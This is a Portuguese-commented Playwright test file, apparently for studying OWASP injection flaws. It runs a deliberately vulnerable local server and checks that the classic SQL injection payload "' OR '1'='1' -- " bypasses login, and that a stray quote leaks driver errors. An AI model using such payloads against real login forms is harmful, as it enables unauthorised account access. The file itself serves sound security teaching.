// Exemplo didatico: servidor local propositalmente vulneravel (vulnerable-server.mjs)
// onde o mesmo tipo de payload classico de SQLi consegue burlar o login.

import { test, expect, request } from '@playwright/test'
import { spawn, ChildProcess } from 'node:child_process'

const PORT = 4001
const BASE_URL = `http://localhost:${PORT}`

let servidor: ChildProcess

test.beforeAll(async () => {
  servidor = spawn('node', ['study-owasp-top10/vulnerable-server.mjs'], {
    env: { ...process.env, VULN_SERVER_PORT: String(PORT) },
    stdio: 'pipe',
  })

  // Espera o servidor responder antes de comecar os testes.
  const contexto = await request.newContext()
  await expect(async () => {
    const resposta = await contexto.post(`${BASE_URL}/login`, { data: { email: '', senha: '' } })
    expect(resposta.status()).toBe(401)
  }).toPass({ timeout: 10_000 })
  await contexto.dispose()
})

test.afterAll(() => {
  servidor.kill()
})

test.describe('OWASP A03:2021-Injection — bypass de login via SQL Injection', () => {
  test('sanidade: login com credencial errada continua sendo recusado', async ({ request }) => {
    const resposta = await request.post(`${BASE_URL}/login`, {
      data: { email: 'admin@estudo-seguranca.local', senha: 'senha-errada' },
    })
    expect(resposta.status()).toBe(401)
  })

  test('BRECHA: payload clássico de SQLi no campo email autentica sem saber a senha', async ({ request }) => {
    const resposta = await request.post(`${BASE_URL}/login`, {
      data: {
        email: "' OR '1'='1' -- ",
        senha: 'qualquer-coisa-aqui',
      },
    })
    const corpo = await resposta.json()

    // Isto e o oposto do assert usado na suite real (resultadoSeguro):
    // aqui a gente PROVA a brecha esperando exatamente o que nao deveria
    // acontecer — autenticacao bem-sucedida sem a senha correta.
    expect(resposta.status(), 'a injection retornou 200 — bypass de autenticação confirmado').toBe(200)
    expect(corpo.autenticado, 'logou como usuário existente sem saber a senha').toBe(true)
    expect(corpo.usuario.email, 'o usuário retornado é o admin real da base').toBe('admin@estudo-seguranca.local')
  })

  test('BRECHA: payload malformado quebra a sintaxe SQL e vaza detalhe do banco (erro 500)', async ({ request }) => {
    // Uma aspa simples solta desbalanceia a query montada por concatenação —
    // o driver rejeita a sintaxe e a mensagem de erro interna vaza na resposta.
    const resposta = await request.post(`${BASE_URL}/login`, {
      data: { email: "qualquer' coisa", senha: 'x' },
    })
    const corpo = await resposta.json()

    expect(resposta.status()).toBe(500)
    expect(corpo.erro, 'a resposta vaza a mensagem de erro do driver SQL').toContain('syntax error')
  })
})
